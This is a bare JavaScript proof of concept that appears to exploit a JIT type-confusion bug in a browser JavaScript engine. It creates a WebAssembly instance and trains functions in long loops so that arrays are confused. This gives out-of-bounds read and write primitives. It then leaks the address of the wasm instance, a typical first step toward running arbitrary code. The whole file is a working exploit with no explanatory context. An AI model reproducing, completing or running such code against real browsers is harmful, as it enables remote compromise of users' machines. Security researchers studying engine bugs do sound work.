var code = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0, 1, 133, 128, 128, 128, 0, 1, 96, 0, 1, 127, 3, 130, 128, 128, 128, 0, 1, 0, 4, 132, 128, 128, 128, 0, 1, 112, 0, 0, 5, 131, 128, 128, 128, 0, 1, 0, 1, 6, 129, 128, 128, 128, 0, 0, 7, 145, 128, 128, 128, 0, 2, 6, 109, 101, 109, 111, 114, 121, 2, 0, 4, 109, 97, 105, 110, 0, 0, 10, 138, 128, 128, 128, 0, 1, 132, 128, 128, 128, 0, 0, 65, 42, 11]);
var module = new WebAssembly.Module(code);
var instance = new WebAssembly.Instance(module);
var main = instance.exports.main;

function foo(y) { x = y; }
function oobRead() { return [x[20],x[24]]; }
function oobWrite(addr) { x[24] = addr; }

var arr0 = new Array(10); arr0.fill(1);arr0.a = 1;
var arr1 = new Array(10); arr1.fill(2);arr1.a = 1;
var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
var x = arr0;
var arr = new Array(30); arr.fill(4); arr.a = 1;
var b = new Array(1); b.fill(1);
var writeArr = [1.1];

for (let i = 0; i < 19321; i++) {
  if (i == 19319) arr2[0] = 1.1;
  foo(arr1);
}
x[0] = 1.1;
for (let i = 0; i < 20000; i++) { oobRead(); }
for (let i = 0; i < 20000; i++) oobWrite(1.1);
foo(arr);

var view = new ArrayBuffer(24);
var dblArr = new Float64Array(view);
var intView = new Int32Array(view);
var bigIntView = new BigInt64Array(view);
b[0] = instance;
var addrs = oobRead();
function ftoi32(f) { dblArr[0] = f; return [intView[0], intView[1]]; }
var out = {addrs: addrs.map(v=>String(v)), a0: ftoi32(addrs[0]), a1: ftoi32(addrs[1]), x0: String(x[0]), xlen: x.length, blen: b.length};
JSON.stringify(out);
